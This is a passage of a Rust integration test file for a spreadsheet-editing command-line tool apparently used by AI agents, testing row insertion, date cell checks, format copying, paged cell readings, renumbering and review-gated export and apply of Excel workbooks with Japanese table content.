                "--reason",
                "行を追加",
                "--dry-run",
            ],
            true,
        )
    };
    let partial = insert("- {A: 3, C: 追加}\n");
    assert_eq!(
        partial["left_empty"],
        json!({"add-rows-1-1": {"E": "桁数 / 整数部", "F": "小数部", "G": "備考"}}),
        "{partial}"
    );
    let full = insert("- {A: 3, C: 追加, E: 8, F: 2, G: 備考あり}\n");
    assert!(full.get("left_empty").is_none(), "{full}");
}

/// A date cell holds a serial number; agents gave its before as the date
/// the sheet shows, as they give its after.
#[test]
fn a_date_cell_is_named_by_the_date_it_shows_in_before_and_after() {
    use crate::support::hard_cases::{BODY, HEAD, Sheet, workbook};
    let mut sheet = Sheet::default();
    sheet.put("A1", "更新日", HEAD);
    sheet.put("B1", "46296", BODY.formatted("yyyy/mm/dd"));
    let (_temp, store) = project_bytes("dates.xlsx", &workbook(vec![("表紙".into(), sheet)]), true);
    let written = values(
        &store,
        "dates.xlsx",
        false,
        json!([{"sheet":"表紙","cell":"B1","before":"2026/10/01","after":"2026/12/12"}]),
        true,
    );
    assert_eq!(written["edits"], 1, "{written}");
    // Another date is not the one the cell shows.
    let refused = values(
        &store,
        "dates.xlsx",
        false,
        json!([{"sheet":"表紙","cell":"B1","before":"2026/10/01","after":"2026/12/13"}]),
        false,
    );
    assert_eq!(refused["error"]["code"], "before_mismatch", "{refused}");
}

/// The change marks beside a table have no heading: agents keyed a new
/// row by the table's headings and the mark column's letter together.
#[test]
fn a_new_row_is_keyed_by_headings_and_the_letters_of_columns_without_one() {
    use crate::support::hard_cases::{BODY, HEAD, Sheet, workbook};
    let mut sheet = Sheet::default();
    sheet.put("B1", "No", HEAD);
    sheet.put("C1", "項目名", HEAD);
    sheet.put("D1", "説明", HEAD);
    sheet.put("A2", "△1.1", BODY);
    sheet.put("B2", "1", BODY);
    sheet.put("C2", "金額", BODY);
    sheet.put("D2", "税抜", BODY);
    let (_temp, store) = project_bytes("io.xlsx", &workbook(vec![("項目".into(), sheet)]), true);
    let insert = |values: &str, expected: bool| {
        fs::write(store.root.join("row.yml"), values).unwrap();
        cli(
            &store,
            &[
                "rows",
                "insert",
                "io.xlsx",
                "--sheet",
                "項目",
                "--after",
                "2",
                "--values",
                "row.yml",
                "--reason",
                "行を追加",
                "--dry-run",
            ],
            expected,
        )
    };
    let mixed = insert("- {A: △1.2, No: 2, 項目名: 消費税額}\n", true);
    assert_eq!(
        mixed["written"],
        json!({"add-rows-1-1": {"A": "△1.2", "B": 2, "C": "消費税額"}}),
        "{mixed}"
    );
    assert_eq!(
        mixed["left_empty"],
        json!({"add-rows-1-1": {"D": "説明"}}),
        "{mixed}"
    );
    // A letter the heading row does not hold names a column only where the
    // sheet has cells.
    let refused = insert("- {Q: x, 項目名: 消費税額}\n", false);
    assert_eq!(refused["error"]["code"], "invalid_values", "{refused}");
    assert!(
        refused["error"]["message"]
            .as_str()
            .unwrap()
            .contains("the sheet uses no column Q"),
        "{refused}"
    );
}

#[test]
fn formats_copied_from_one_cell_across_a_row_are_warned_of() {
    use crate::support::hard_cases::{BODY, HEAD, Sheet, workbook};
    let mut sheet = Sheet::default();
    sheet.merge("A1:B1", "版数", HEAD);
    sheet.put("C1", "改訂内容", HEAD);
    sheet.merge("A2:B2", "1.0", BODY);
    sheet.put("C2", "初版", BODY);
    let (_temp, store) = project_bytes("rev.xlsx", &workbook(vec![("履歴".into(), sheet)]), true);
    let format = |range: &str| {
        cli(
            &store,
            &[
                "format",
                "rev.xlsx",
                "--sheet",
                "履歴",
                "--range",
                range,
                "--from",
                "A2",
                "--reason",
                "書式を写す",
                "--dry-run",
            ],
            true,
        )
    };
    // The merge A2:B2 heads takes its format across its own width unwarned.
    let narrow = format("A3:B3");
    assert!(narrow.get("warnings").is_none(), "{narrow}");
    let wide = format("A3:C3");
    let warning = wide["warnings"][0].as_str().unwrap_or_default();
    assert!(
        warning.contains("cells copy --formats-only")
            && warning.contains("rows insert --style-from"),
        "{wide}"
    );
}

/// Rows, cells and readings are named as the sheet shows them now: a row
/// number after the rows inserted before, a reading at the addresses the
/// next edit names, with the values edited and the cells of inserted rows.
#[test]
fn rows_and_readings_are_named_as_the_sheet_shows_them_now() {
    let (_temp, store) = project_bytes("grid.xlsx", &grid_book(), true);
    fs::write(store.root.join("first.yml"), "- {A: 9, B: 先頭}\n").unwrap();
    cli(
        &store,
        &[
            "rows",
            "insert",
            "grid.xlsx",
            "--sheet",
            "一覧",
            "--after",
            "1",
            "--values",
            "first.yml",
            "--id",
            "top",
            "--reason",
            "行を追加",
        ],
        true,
    );
    // Row 4 shows the original's row 3 now: the new row goes under it.
    fs::write(store.root.join("second.yml"), "- {A: 8, B: 途中}\n").unwrap();
    let second = cli(
        &store,
        &[
            "rows",
            "insert",
            "grid.xlsx",
            "--sheet",
            "一覧",
            "--after",
            "4",
            "--values",
            "second.yml",
            "--id",
            "mid",
            "--reason",
            "行を追加",
        ],
        true,
    );
    assert_eq!(second["span"], json!({"first":"5","last":"5"}), "{second}");
    assert_eq!(second["neighbors"]["above"]["key"], "r3", "{second}");
    // The key of a row of the original names it wherever it is shown.
    let keyed = cli(
        &store,
        &[
            "rows",
            "insert",
            "grid.xlsx",
            "--sheet",
            "一覧",
            "--after",
            "r3",
            "--reason",
            "行を追加",
            "--dry-run",
        ],
        true,
    );
    assert_eq!(keyed["span"], json!({"first":"5","last":"5"}), "{keyed}");
    values(
        &store,
        "grid.xlsx",
        false,
        json!([{"sheet":"一覧","cell":"C6","before":4000,"after":4500}]),
        true,
    );
    let read = cli(
        &store,
        &[
            "extraction-read",
            "grid.xlsx",
            "--sheet",
            "一覧",
            "--cell",
            "B2",
            "--cell",
            "B3",
            "--cell",
            "B5",
            "--cell",
            "C6",
        ],
        true,
    );
    let listed: Vec<(&str, &Value)> = read["sheets"][0]["cells"]
        .as_array()
        .unwrap()
        .iter()
        .map(|item| (item["address"].as_str().unwrap(), &item["value"]))
        .collect();
    assert_eq!(
        listed,
        [
            ("B2", &json!("先頭")),
            ("B3", &json!("品目2")),
            ("B5", &json!("途中")),
            ("C6", &json!(4500)),
        ],
        "{read}"
    );
    let candidate = export(&store, "grid.xlsx", "grid.xlsx");
    let written = cells(fs::read(&candidate).unwrap(), "一覧");
    for (address, value) in listed {
        assert_eq!(written.get(address), Some(value), "{address}: {written:?}");
    }
}

/// A reading on stdout takes as many cells as fit in a reply, more than a
/// hundred when they are short, and leaves none out to fit: each cell is
/// listed once, in its sheet, without its sheet, ID or false style flags;
/// a sheet's merges are on the page of its first cell, and the pages after
/// list it by its name.
#[test]
fn readings_page_their_cells_in_their_sheets_as_many_as_fit() {
    use crate::support::hard_cases::{BODY, Sheet, workbook};
    let mut table = Sheet::default();
    for row in 1..=200 {
        table.put(&format!("A{row}"), &format!("品目{row}"), BODY);
        table.put(&format!("B{row}"), &format!("{}", row * 10), BODY);
        table.put(&format!("C{row}"), "備考", BODY);
    }
    for row in 1..=40 {
        table.merge(&format!("E{row}:F{row}"), "", BODY);
    }
    let mut notes = Sheet::default();
    notes.put("A1", "注記", BODY);
    let (_temp, store) = project_bytes(
        "long.xlsx",
        &workbook(vec![("表".into(), table), ("注記".into(), notes)]),
        true,
    );
    let mut listed = std::collections::BTreeSet::new();
    let mut offset = 0;
    let mut pages = 0;
    loop {
        let offset_text = offset.to_string();
        let read = cli(
            &store,
            &["extraction-read", "long.xlsx", "--offset", &offset_text],
            true,
        );
        pages += 1;
        assert!(
            serde_json::to_vec(&read).unwrap().len() < 16 * 1024,
            "{read}"
        );
        assert!(read.get("omitted_fields").is_none(), "{read}");
        assert!(read.get("items").is_none(), "{read}");
        let returned = read["page"]["returned"].as_u64().unwrap();
        let mut counted = 0;
        for sheet in read["sheets"].as_array().unwrap() {
            let name = sheet["name"].as_str().unwrap();
            let cells = sheet["cells"].as_array().unwrap();
            if name == "表" {
                // The merges are on the first page only.
                assert_eq!(sheet.get("merges").is_some(), offset == 0, "{sheet}");
                if offset > 0 {
                    let keys: Vec<&String> = sheet.as_object().unwrap().keys().collect();
                    assert_eq!(keys, ["cells", "name"], "{sheet}");
                }
            }
            for cell in cells {
                for key in ["sheet", "id"] {
                    assert!(cell.get(key).is_none(), "{cell}");
                }
                for flags in [&cell["style"], &cell["font"]] {
                    if let Some(flags) = flags.as_object() {
                        assert!(flags.values().all(|flag| flag != false), "{cell}");
                    }
                }
                let address = cell["address"].as_str().unwrap();
                assert!(
                    listed.insert((name.to_owned(), address.to_owned())),
                    "{cell}"
                );
                counted += 1;
            }
        }
        assert_eq!(counted, returned, "{read}");
        if offset == 0 {
            assert!(returned > 100, "{}", read["page"]);
        }
        match read["page"]["next_offset"].as_u64() {
            Some(next) => offset = next,
            None => {
                assert_eq!(listed.len() as u64, read["page"]["total"], "{read}");
                break;
            }
        }
    }
    assert!(pages > 1, "{pages}");
    assert!(listed.contains(&("注記".to_owned(), "A1".to_owned())));
    // A limit still bounds the page.
    let limited = cli(
        &store,
        &["extraction-read", "long.xlsx", "--limit", "5"],
        true,
    );
    assert_eq!(limited["page"]["returned"], 5, "{limited}");
    assert_eq!(limited["sheets"][0]["cells"].as_array().unwrap().len(), 5);
    // Cells read by their addresses are listed in their sheets alone.
    let cell = cli(
        &store,
        &["extraction-read", "long.xlsx", "--cell", "A1"],
        true,
    );
    let sheets: Vec<&Value> = cell["sheets"].as_array().unwrap().iter().collect();
    assert_eq!(sheets.len(), 2, "{cell}");
    let cell = cli(
        &store,
        &["extraction-read", "long.xlsx", "--cell", "B2"],
        true,
    );
    let sheets = cell["sheets"].as_array().unwrap();
    assert_eq!(sheets.len(), 1, "{cell}");
    assert_eq!(sheets[0]["name"], "表", "{cell}");
    assert_eq!(sheets[0]["cells"][0]["value"], 20, "{cell}");
}

/// An export says where it no longer keeps the form of the original, and
/// apply waits for it: an inserted row given another look than the row it
/// was inserted like, and records moved down by writing their values over
/// the cells below.
#[test]
fn exports_that_lose_the_form_are_refused_by_apply() {
    use crate::support::hard_cases::{BODY, HEAD, Sheet, workbook};
    let mut sheet = Sheet::default();
    sheet.merge("A1:B1", "版数", HEAD);
    sheet.put("C1", "改訂内容", HEAD);
    for (row, version, text) in [(2, "1.0", "初版"), (3, "1.1", "項目追加")] {
        sheet.merge(
            &format!("A{row}:B{row}"),
            version,
            BODY.aligned("horizontal=\"center\""),
        );
        sheet.put(&format!("C{row}"), text, BODY);
    }
    let (_temp, store) = project_bytes("rev.xlsx", &workbook(vec![("履歴".into(), sheet)]), true);
    fs::write(store.root.join("row.yml"), "- {A: '1.2', C: 桁数変更}\n").unwrap();
    cli(
        &store,
        &[
            "rows",
            "insert",
            "rev.xlsx",
            "--sheet",
            "履歴",
            "--after",
            "3",
            "--values",
            "row.yml",
            "--reason",
            "改訂を追加",
        ],
        true,
    );
    let export = |name: &str| {
        cli(
            &store,
            &["review", "rev.xlsx", "--reviewer", "fixture"],
            true,
        );
        cli(
            &store,
            &["export", "rev.xlsx", "--out", name, "--no-render"],
            true,
        )
    };
    let apply = |more: &[&str], expected: bool| {
        let mut args = vec![
            "apply",
            "rev.xlsx",
            "--reviewer",
            "fixture",
            "--reason",
            "fixture",
            "--layout-reviewed",
        ];
        args.extend(more);
        cli(&store, &args, expected)
    };
    // The row as inserted is like the row above it.
    let kept = export("kept.xlsx");
    assert!(kept.get("form_differences").is_none(), "{kept}");
    assert!(kept["next_actions"][0].as_str().unwrap().contains("apply"));
    // The centred look of the version laid over the whole row.
    cli(
        &store,
        &[
            "format",
            "rev.xlsx",
            "--sheet",
            "履歴",
            "--range",
            "A4:C4",
            "--from",
            "A2",
            "--reason",
            "書式を写す",
        ],
        true,
    );
    let lost = export("lost.xlsx");
    assert_eq!(
        lost["form_differences"],
        json!([{"kind":"inserted_row_unlike","sheet":"履歴","row":4,"like_row":3,"differs":{"format":"C"}}]),
        "{lost}"
    );
    assert!(lost.get("next_actions").is_none(), "{lost}");
    assert!(
        lost["detail"]
            .as_str()
            .unwrap()
            .contains("operations remove")
    );
    let refused = apply(&[], false);
    assert_eq!(refused["error"]["code"], "form_differs", "{refused}");
    assert_eq!(
        refused["error"]["form_differences"],
        lost["form_differences"]
    );
    assert_eq!(
        apply(&["--form-differences-accepted"], true)["state"],
        "adopted"
    );

    // Records moved down by value in place of a row inserted.
    let mut sheet = Sheet::default();
    sheet.put("A1", "コード", HEAD);
    for (row, code) in [(2, "E100"), (3, "E101"), (4, "E102")] {
        sheet.put(&format!("A{row}"), code, BODY);
    }
    let (_temp, store) = project_bytes("codes.xlsx", &workbook(vec![("表".into(), sheet)]), true);
    values(
        &store,
        "codes.xlsx",
        false,
        json!([
            {"sheet":"表","cell":"A3","before":"E101","after":"E100a"},
            {"sheet":"表","cell":"A4","before":"E102","after":"E101"},
            {"sheet":"表","cell":"A5","before":null,"after":"E102"},
        ]),
        true,
    );
    cli(
        &store,
        &["review", "codes.xlsx", "--reviewer", "fixture"],
        true,
    );
    let shifted = cli(
        &store,
        &[
            "export",
            "codes.xlsx",
            "--out",
            "shifted.xlsx",
            "--no-render",
        ],
        true,
    );
    assert_eq!(
        shifted["form_differences"],
        json!([{"kind":"values_shifted_down","sheet":"表","cells":"A4:A5"}]),
        "{shifted}"
    );
    let refused = cli(
        &store,
        &[
            "apply",
            "codes.xlsx",
            "--reviewer",
            "fixture",
            "--reason",
            "fixture",
            "--layout-reviewed",
        ],
        false,
    );
    assert_eq!(refused["error"]["code"], "form_differs", "{refused}");
}

/// Numbers written by hand into the running numbers of a table, without
/// --renumber, are checked against the records around them: one that does
/// not go on from the record above, or that the record below still holds,
/// is warned of with --renumber; numbers that start again at 1 in each
/// record are not running numbers of the table.
#[test]
fn numbers_written_by_hand_that_break_the_run_are_warned_of() {
    use crate::support::hard_cases::{BODY, HEAD, Sheet, workbook};
    let mut sheet = Sheet::default();
    sheet.put("A1", "No", HEAD);
    sheet.put("B1", "項目", HEAD);
    for (row, name) in [(2, "得意先"), (3, "受注日"), (4, "納期"), (5, "数量")] {
        sheet.put(&format!("A{row}"), &(row - 1).to_string(), BODY);
        sheet.put(&format!("B{row}"), name, BODY);
    }
    // Indexes whose columns are numbered again in each of them.
    let mut indexes = Sheet::default();
    for (row, index, order) in [(2, "1", "1"), (3, "", "2"), (4, "2", "1"), (5, "", "2")] {
        if !index.is_empty() {
            indexes.put(&format!("A{row}"), index, BODY);
        }
        indexes.put(&format!("C{row}"), order, BODY);
    }
    let (_temp, store) = project_bytes(
        "items.xlsx",
        &workbook(vec![("定義".into(), sheet), ("索引".into(), indexes)]),
        true,
    );
    let warnings = |sheet: &str, after: &str, values: &str| -> Vec<String> {
        fs::write(store.root.join("row.yml"), values).unwrap();
        let reply = cli(
            &store,
            &[
                "rows",
                "insert",
                "items.xlsx",
                "--sheet",
                sheet,
                "--after",
                after,
                "--values",
                "row.yml",
                "--reason",
                "項目を追加",
                "--dry-run",
            ],
            true,
        );
        reply["warnings"]
            .as_array()
            .into_iter()
            .flatten()
            .filter_map(Value::as_str)
            .filter(|warning| warning.contains("running numbers"))
            .map(str::to_owned)
            .collect()
    };
    // The run goes on with 5 after the last record.
    let wrong = warnings("定義", "5", "- {No: 4, 項目: 単価}\n");
    assert_eq!(wrong.len(), 1, "{wrong:?}");
    assert!(
        wrong[0].contains("A6 is written 4 where the run goes on with 5")
            && wrong[0].contains("--renumber A"),
        "{wrong:?}"
    );
    assert!(warnings("定義", "5", "- {No: 5, 項目: 単価}\n").is_empty());
    // Inside the table the record below still holds the number written.
    let repeated = warnings("定義", "3", "- {No: 3, 項目: 単価}\n");
    assert!(
        repeated.len() == 1 && repeated[0].contains("the records below still number from 3"),
        "{repeated:?}"
    );
    // The order of the columns starts again in the new index.
    assert!(warnings("索引", "5", "- {A: 3, C: 1}\n- {C: 2}\n").is_empty());
}

/// Rows inserted with --renumber take the numbers after the record above
/// them, and the records below that continued the run follow: the next
/// table's numbers, which start again, stay.
#[test]
fn inserted_rows_take_their_numbers_and_the_records_below_follow() {
    use crate::support::hard_cases::{BODY, HEAD, Sheet, workbook};
    let mut sheet = Sheet::default();
    sheet.put("A1", "No", HEAD);
    sheet.put("B1", "項目", HEAD);
    for (row, name) in [(2, "得意先"), (3, "受注日"), (4, "納期"), (5, "数量")] {
        sheet.put(&format!("A{row}"), &(row - 1).to_string(), BODY);
        sheet.put(&format!("B{row}"), name, BODY);
    }
    sheet.put("A7", "No", HEAD);
    sheet.put("B7", "メッセージ", HEAD);
    sheet.put("A8", "1", BODY);
    sheet.put("B8", "必須です", BODY);
    let (_temp, store) = project_bytes("items.xlsx", &workbook(vec![("定義".into(), sheet)]), true);
    fs::write(store.root.join("row.yml"), "- {項目: 単価}\n").unwrap();
    let insert = |id: &str, after: &str| {
        cli(
            &store,
            &[
                "rows",
                "insert",
                "items.xlsx",
                "--sheet",
                "定義",
                "--after",
                after,
                "--values",
                "row.yml",
                "--renumber",
                "a",
                "--id",
                id,
                "--reason",
                "項目を追加",
            ],
            true,
        )
    };
    let reply = insert("unit", "3");
    assert_eq!(
        reply["renumbered"],
        json!({"column":"A","inserted":{"A4":3},
            "following":{"first":"A5","last":"A6","cells":2,"by":1,"was":"3-4","now":"4-5"}}),
        "{reply}"
    );
    // The column numbered is not one left empty.
    assert!(reply.get("left_empty").is_none(), "{reply}");
    let candidate = export(&store, "items.xlsx", "items.xlsx");
    let written = cells(fs::read(&candidate).unwrap(), "定義");
    let column: Vec<Value> = (2..=9)
        .map(|row| {
            written
                .get(&format!("A{row}"))
                .cloned()
                .unwrap_or(Value::Null)
        })
        .collect();
    assert_eq!(
        serde_json::to_value(column).unwrap(),
        json!([1, 2, 3, 4, 5, null, "No", 1]),
        "{written:?}"
    );
    // The same command again finds the rows there and numbers nothing.
    let again = insert("unit", "3");
    assert_eq!(again["state"], "unchanged", "{again}");
    assert!(again.get("renumbered").is_none(), "{again}");
    // A column of names holds no run to continue.
    let refused = cli(
        &store,
        &[
            "rows",
            "insert",
            "items.xlsx",
            "--sheet",
            "定義",
            "--after",
            "3",
            "--renumber",
            "B",
            "--reason",
            "項目を追加",
        ],
        true,
    );
    assert_eq!(refused["renumbered"]["state"], "not_written", "{refused}");
    assert_eq!(refused["renumbered"]["error"]["code"], "invalid_renumber");
}

/// An operation is taken back by its ID given after the document, as well
/// as by --id.
#[test]
fn operations_are_removed_by_an_id_given_after_the_document() {
    let (_temp, store) = project_bytes("grid.xlsx", &grid_book(), true);
    for id in ["one", "two"] {
        cli(
            &store,
            &[
                "rows",
                "insert",
                "grid.xlsx",
                "--sheet",
                "一覧",
                "--after",
                "1",
                "--id",
                id,
                "--reason",
                "行を追加",
            ],
            true,
        );
    }
    cli(&store, &["operations", "remove", "grid.xlsx", "two"], true);
    cli(
        &store,
        &["operations", "remove", "grid.xlsx", "--id", "one"],
        true,
    );
    let listed = cli(&store, &["operations", "list", "grid.xlsx"], true);
    assert_eq!(listed["items"], json!([]), "{listed}");
}
